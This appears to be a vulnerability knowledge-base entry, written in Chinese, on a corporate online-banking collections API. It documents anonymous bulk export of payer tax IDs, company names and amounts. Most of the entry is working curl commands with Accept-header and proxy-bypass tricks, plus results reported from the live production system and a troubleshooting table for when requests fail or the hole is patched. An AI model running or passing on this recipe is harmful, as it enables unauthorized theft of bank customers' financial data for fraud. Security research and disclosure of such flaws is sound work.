# OBE 收款 BFF cobros-sin-identificar-archivo 匿名全量导出

> 本条是 kb#1284（OBE cobros/recaudaciones BFF 整族缺失鉴权）的**导出面实证补充**。
> kb#1284 用 JSON 分页取样（count=5）；本条记录 `-archivo` 报表端点一次导出全量的能力。
> 真实企业名/CUIT/入账账号均已脱敏。

## 0. 目标形态

- 企业网银 SPA：`https://<OBE_HOST>/obe/`
- 模块 BFF：`/obe/modulos/cobros/recaudaciones/api/v1.0/`
- 导出端点：`/cobros-sin-identificar-archivo`
- 同数据 JSON 端点：`/cobros-sin-identificar`
- 后端 .NET，服务端以固定默认身份上下文出数，不校验会话

## 1. 前置

- 443 可达，零账号/零 Cookie/零 Authorization
- 本机有代理时必须 `curl --noproxy '*'`（Python `trust_env=False`）
- 间隔 ≥1s；只取一次作证，避免压生产库

## 2. 一击导出 CSV（核心：必须显式设 Accept）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" -H 'Accept: text/csv' \
  'https://<OBE_HOST>/obe/modulos/cobros/recaudaciones/api/v1.0/cobros-sin-identificar-archivo?page=1&count=1000' \
  -o all.csv -w '%{http_code} %{size_download} %{content_type}\n'
```

命中：

```text
200 1551777 text/csv
```

```bash
wc -l all.csv     # 12682（表头 + 12,681 条）
head -3 all.csv
```

样本字段（已脱敏）：

```text
<REDACTED_COMPANY_A>/<REDACTED_CUIT_A>/1637934.64
<REDACTED_COMPANY_B>/<REDACTED_CUIT_B>/457203.57
<REDACTED_COMPANY_C>/<REDACTED_CUIT_C>/7016781.16
```

统计口径：唯一付款方证件 2,262 个、唯一企业名 2,283 个、金额合计约 ARS 55,874,623,739.60、日期跨度 2025-02-25 ~ 2026-11-12、入账账号全部为同一账号、状态 Confirmado 12,679 / Anulado 2。

## 3. XLSX 变体

```bash
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/vnd.ms-excel' \
  'https://<OBE_HOST>/obe/modulos/cobros/recaudaciones/api/v1.0/cobros-sin-identificar-archivo?page=1&count=1000' \
  -o all.xlsx -w '%{http_code} %{size_download} %{content_type}\n'
# 200 719544 application/vnd.ms-excel（PK/ZIP 头，XLSX 正常）
```

## 4. JSON 分页交叉验证

```bash
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  'https://<OBE_HOST>/obe/modulos/cobros/recaudaciones/api/v1.0/cobros-sin-identificar?page=1&count=1000'
```

```json
{"currentPage":1,"pageCount":13,"pageSize":1000,
 "data":[{"idMovimiento":..., "numeroDocumentoDeudor":"<REDACTED_CUIT>",
          "razonSocial":"<REDACTED_COMPANY>", "importePagado":1637934.64, ...}]}
```

`pageCount=13 × pageSize=1000` 与 CSV 12,681 条一致 → 排除「单个端点伪造数据」。

## 5. 关键坑：默认 Accept 会 500

不设 `Accept` 时后端抛 `NullReferenceException`（500）。这不是「没有导出功能」，而是导出实现依赖 Accept 协商。补 `Accept: text/csv` 或 `application/vnd.ms-excel` 即成功。

## 6. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 401/403 | 打到 legacy `/obe/api/*`，或已修复 | 核对为新 BFF `/obe/modulos/*/api/*` |
| 500 NullReferenceException | 没带 Accept | 加 `Accept: text/csv` |
| 200 但 body 是 HTML | 本机代理 / SPA fallback | `--noproxy '*'`，看 content-type |
| 429 / 连接重置 | 速率过高 | 间隔 ≥1s |
| data 为空 | 该默认身份名下无记录 | 换 `-archivo` 端点或其它模块 |

## 7. 影响评价

- 一次性导出全量未识别收款流水：付款方 CUIT/企业名、金额、支付方式、日期、入账账号
- 属于大规模客户/商户金融数据泄露，可用于对账诈骗、社工、伪造付款通知
- 定级：high（bulk data export）